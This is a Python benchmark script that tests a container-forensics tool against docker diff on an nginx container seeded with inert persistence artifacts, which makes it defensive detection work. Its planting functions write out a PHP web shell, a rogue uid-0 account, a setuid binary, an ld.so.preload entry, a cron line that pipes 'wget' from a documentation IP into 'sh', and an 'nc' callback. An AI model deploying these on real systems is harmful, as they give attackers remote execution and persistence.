"""Container drift: argus hunt --container vs docker diff on a running nginx container.

Needs a Linux Docker host and root (CI runs it on main, nightly and on demand):

    sudo python3 bench/container.py

1. **The box:** the official ``nginx`` image (Debian-based) is started.
2. **Normal life:** pages are served, ``nginx.conf`` is edited and reloaded, a site is deployed with
   ``docker cp``, and someone debugging installs ``procps`` with apt inside the container.
3. **The plants**, all inert (no listener, no payload, documentation IPs; the "implants" are copies
   of ``true`` and ``sleep``):

   ===========================================  ============================================
   web shell disguised as an upload             ``/usr/share/nginx/html/uploads/avatar.jpg.php``
   modified package binary, mtime restored      ``/usr/bin/yes``
   root SSH key                                 ``/root/.ssh/authorized_keys``
   extra uid-0 account                          ``/etc/passwd``
   setuid binary in a hidden tmp directory      ``/var/tmp/.font-unix/.sd``
   program running from a hidden tmp directory  ``/tmp/.ICE-unix/.k`` (a running ``sleep``)
   program running from a file since deleted    ``/usr/local/bin/kworker`` (a running ``sleep``)
   preload library no package installed         ``/usr/lib/<triplet>/libnss_cache.so.2``
   dynamic linker preload                       ``/etc/ld.so.preload``
   ===========================================  ============================================

   ``--flavor alpine`` runs ``nginx:1.27-alpine`` instead (apk, musl, busybox), installs ``procps``
   with apk, and swaps the Debian-only plants for Alpine's own: busybox itself modified, a busybox
   applet link (``/bin/netstat``) pointed at the setuid plant, a ``/etc/periodic/15min`` job and an
   OpenRC ``/etc/local.d`` start script. musl has no ``ld.so.preload``, so that plant is left out.

4. **The comparison:** ``docker diff`` and ``argus hunt --container``, on the same container. The
   script records lines, where each plant lands, high-or-worse noise and time. It also checks that
   ``docker diff`` is the same before and after the hunt, which proves argus changed nothing.
"""

from __future__ import annotations

import argparse
import contextlib
import json
import os
import subprocess
import sys
import tempfile
import time
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
NAME = "argus-bench-web"

DEBIAN_PLANTS: tuple[tuple[str, str], ...] = (
    ("web shell disguised as an upload", "usr/share/nginx/html/uploads/avatar.jpg.php"),
    ("modified package binary, mtime restored", "usr/bin/yes"),
    ("root SSH key", "root/.ssh/authorized_keys"),
    ("extra uid-0 account", "etc/passwd"),
    ("setuid binary in a hidden tmp directory", "var/tmp/.font-unix/.sd"),
    ("program running from a hidden tmp directory", "tmp/.ICE-unix/.k"),
    # Not /dev/shm: Docker mounts it noexec inside containers. The file is gone; only the process shows it.
    ("program running from a file since deleted", "usr/local/bin/kworker"),
    ("preload library no package installed", "usr/lib/x86_64-linux-gnu/libnss_cache.so.2"),
    ("dynamic linker preload", "etc/ld.so.preload"),
)
ALPINE_PLANTS: tuple[tuple[str, str], ...] = (
    ("web shell disguised as an upload", "usr/share/nginx/html/uploads/avatar.jpg.php"),
    ("busybox modified, mtime restored", "bin/busybox"),
    ("busybox applet link redirected to the setuid plant", "bin/netstat"),
    ("root SSH key", "root/.ssh/authorized_keys"),
    ("extra uid-0 account", "etc/passwd"),
    ("setuid binary in a hidden tmp directory", "var/tmp/.font-unix/.sd"),
    ("busybox crond job", "etc/periodic/15min/sync"),
    ("OpenRC local start script", "etc/local.d/net.start"),
    ("program running from a hidden tmp directory", "tmp/.ICE-unix/.k"),
    ("program running from a file since deleted", "usr/local/bin/kworker"),
)


def sh(*cmd: str, check: bool = True) -> str:
    proc = subprocess.run(cmd, capture_output=True, text=True)
    if check and proc.returncode != 0:
        raise SystemExit(f"{' '.join(cmd)} failed: {proc.stderr.strip()}")
    return proc.stdout


def in_box(script: str, detach: bool = False) -> str:
    return sh("docker", "exec", *(["-d"] if detach else []), NAME, "sh", "-c", script)


def serve_some_pages(ip: str) -> None:
    for page in ("/", "/index.html", "/missing", "/assets/app.js") * 5:
        with contextlib.suppress(OSError):
            urllib.request.urlopen(f"http://{ip}{page}", timeout=5).read()


def normal_life(ip: str, flavor: str) -> None:
    serve_some_pages(ip)
    in_box("sed -i 's/keepalive_timeout  65/keepalive_timeout  30/' /etc/nginx/nginx.conf && nginx -s reload")
    with tempfile.TemporaryDirectory() as site:
        (Path(site) / "assets").mkdir()
        (Path(site) / "index.html").write_text(
            "<!doctype html><title>shop</title><script src=/assets/app.js></script>\n"
        )
        (Path(site) / "assets" / "app.js").write_text("document.title += ' (live)';\n")
        (Path(site) / "uploads").mkdir()
        (Path(site) / "uploads" / "team.jpg").write_bytes(b"\xff\xd8\xff\xe0 not really a jpeg")
        sh("docker", "cp", f"{site}/.", f"{NAME}:/usr/share/nginx/html/")
    if flavor == "alpine":
        in_box("apk add -q --no-cache procps")
    else:
        in_box("apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq procps >/dev/null")
    serve_some_pages(ip)


def plant_shared() -> None:
    in_box(
        "mkdir -p /usr/share/nginx/html/uploads && "
        "printf '%s\\n' \"<?php system(\\$_GET['c']); ?>\" > /usr/share/nginx/html/uploads/avatar.jpg.php"
    )
    in_box(
        "mkdir -p -m 700 /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBenchOnlyNotARealKey "
        "ops@198.51.100.7' > /root/.ssh/authorized_keys"
    )
    in_box("echo 'toor:x:0:0::/root:/bin/sh' >> /etc/passwd")


def plant_alpine() -> None:
    plant_shared()
    # busybox is running, so it can't be written in place: replace it by renaming over it.
    in_box(
        "cp -p /bin/busybox /bin/.bb && printf '\\0argus-bench-implant\\0' >> /bin/.bb && "
        "touch -r /bin/busybox /bin/.bb && mv /bin/.bb /bin/busybox"
    )
    in_box(
        "mkdir -p /var/tmp/.font-unix && cp /bin/busybox /var/tmp/.font-unix/.sd && chmod 4755 /var/tmp/.font-unix/.sd"
    )
    in_box("ln -sf /var/tmp/.font-unix/.sd /bin/netstat")
    in_box(
        "mkdir -p /etc/periodic/15min && printf '#!/bin/sh\\nwget -qO- http://198.51.100.7/s | sh\\n' "
        "> /etc/periodic/15min/sync && chmod 755 /etc/periodic/15min/sync"
    )
    in_box(
        "mkdir -p /etc/local.d && printf '#!/bin/sh\\n/var/tmp/.font-unix/.sd nc 203.0.113.9 443 &\\n' "
        "> /etc/local.d/net.start && chmod 755 /etc/local.d/net.start"
    )
    in_box("mkdir -p /tmp/.ICE-unix && cp /bin/busybox /tmp/.ICE-unix/.k")
    in_box("exec -a sleep /tmp/.ICE-unix/.k 7200", detach=True)  # busybox picks its applet from argv[0]
    in_box("cp /bin/busybox /usr/local/bin/kworker")
    in_box("exec -a sleep /usr/local/bin/kworker 7200", detach=True)
    time.sleep(1)
    in_box("rm /usr/local/bin/kworker")


def plant_debian() -> None:
    plant_shared()
    in_box(
        "cp -p /usr/bin/yes /tmp/y && printf '\\0argus-bench-implant\\0' >> /usr/bin/yes && "
        "touch -r /tmp/y /usr/bin/yes && rm /tmp/y"
    )
    in_box("mkdir -p /var/tmp/.font-unix && cp /bin/true /var/tmp/.font-unix/.sd && chmod 4755 /var/tmp/.font-unix/.sd")
    in_box("mkdir -p /tmp/.ICE-unix && cp /bin/sleep /tmp/.ICE-unix/.k")
    in_box("exec /tmp/.ICE-unix/.k 7200", detach=True)
    in_box("cp /bin/sleep /usr/local/bin/kworker")
    in_box("exec /usr/local/bin/kworker 7200", detach=True)
    time.sleep(1)
    in_box("rm /usr/local/bin/kworker")
    # Last, since every later program in the container will warn about it.
    in_box(
        "printf '\\177ELF\\002\\001\\001argus-bench-inert-library' > /usr/lib/x86_64-linux-gnu/libnss_cache.so.2 && "
        "echo /usr/lib/x86_64-linux-gnu/libnss_cache.so.2 > /etc/ld.so.preload"
    )


FLAVORS = {
    "debian": ("nginx:1.27", DEBIAN_PLANTS, plant_debian, "container.json"),
    "alpine": ("nginx:1.27-alpine", ALPINE_PLANTS, plant_alpine, "container-alpine.json"),
}


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("--flavor", choices=sorted(FLAVORS), default="debian")
    p.add_argument("--out", help="where to write the results (default: bench/results/<flavor's file>)")
    p.add_argument("--keep", action="store_true", help="leave the container running afterwards, to look at it")
    args = p.parse_args(argv)
    if not sys.platform.startswith("linux") or os.geteuid() != 0:
        print("container.py reads /proc/<pid>/root: run it as root on a Linux Docker host (see the docstring)")
        return 3
    image, plants, plant, out_name = FLAVORS[args.flavor]
    paths = [p for _, p in plants]
    out = Path(args.out or ROOT / "bench" / "results" / out_name)

    sh("docker", "rm", "-f", NAME, check=False)
    sh("docker", "pull", "-q", image)
    sh("docker", "run", "-d", "--name", NAME, image)
    try:
        time.sleep(2)
        net = json.loads(sh("docker", "inspect", NAME))[0]["NetworkSettings"]
        ip = net.get("IPAddress") or next(n["IPAddress"] for n in net["Networks"].values() if n.get("IPAddress"))
        print(f"normal life on {image}: requests, a config reload, a deploy, installing procps ...", flush=True)
        normal_life(ip, args.flavor)
        print("planting ...", flush=True)
        plant()

        before = sh("docker", "diff", NAME)
        t0 = time.perf_counter()
        diff_lines = [ln for ln in sh("docker", "diff", NAME).splitlines() if ln.strip()]
        diff_s = time.perf_counter() - t0
        listed = [ln.split(" ", 1)[1].lstrip("/") for ln in diff_lines]

        print("argus hunt --container ...", flush=True)
        env = dict(os.environ, PYTHONPATH=str(ROOT), NO_COLOR="1")
        t0 = time.perf_counter()
        r = subprocess.run(
            [sys.executable, "-m", "argus", "hunt", "--container", NAME, "--engine", "docker", "--json"],
            capture_output=True, text=True, env=env,
        )  # fmt: skip
        argus_s = time.perf_counter() - t0
        if r.returncode == 3:
            raise SystemExit(f"argus failed: {r.stderr}")
        data = json.loads(r.stdout)
        after = sh("docker", "diff", NAME)
    finally:
        if not args.keep:
            sh("docker", "rm", "-f", NAME, check=False)

    findings = data["findings"]
    norm = [f["path"].lstrip("/") for f in findings]
    rank = {}
    sev = {}
    for i, (path, f) in enumerate(zip(norm, findings, strict=True), 1):
        rank.setdefault(path, i)
        sev.setdefault(path, f["severity"])
    high = [p for p, f in zip(norm, findings, strict=True) if f["severity"] in ("high", "critical")]
    result = {
        "image": image,
        "flavor": args.flavor,
        "plants": [{"name": n, "path": p} for n, p in plants],
        "n": len(plants),
        "docker_diff": {
            "lines": len(diff_lines),
            "listed": sum(p in listed for p in paths),
            "ranks": [listed.index(p) + 1 if p in listed else None for p in paths],
            "s": round(diff_s, 2),
        },
        "argus": {
            "version": data.get("argus", "?"),
            "findings": len(findings),
            "high_or_worse": len(high),
            "found": sum(sev.get(p) in ("high", "critical") for p in paths),
            "ranks": [rank.get(p) for p in paths],
            "severities": [sev.get(p) for p in paths],
            "false_high": sorted({p for p in high if p not in paths}),
            "false_high_count": len({p for p in high if p not in paths}),
            "drift": data.get("container", {}),
            "s": round(argus_s, 1),
        },
        "container_untouched": sorted(before.splitlines()) == sorted(after.splitlines()),  # diff's order varies
        "diff_changed_during_hunt": sorted(set(after.splitlines()) ^ set(before.splitlines())),
    }
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    print(json.dumps({k: result[k] for k in ("docker_diff", "argus", "container_untouched")}, indent=2))
    return 0


if __name__ == "__main__":
    sys.exit(main())
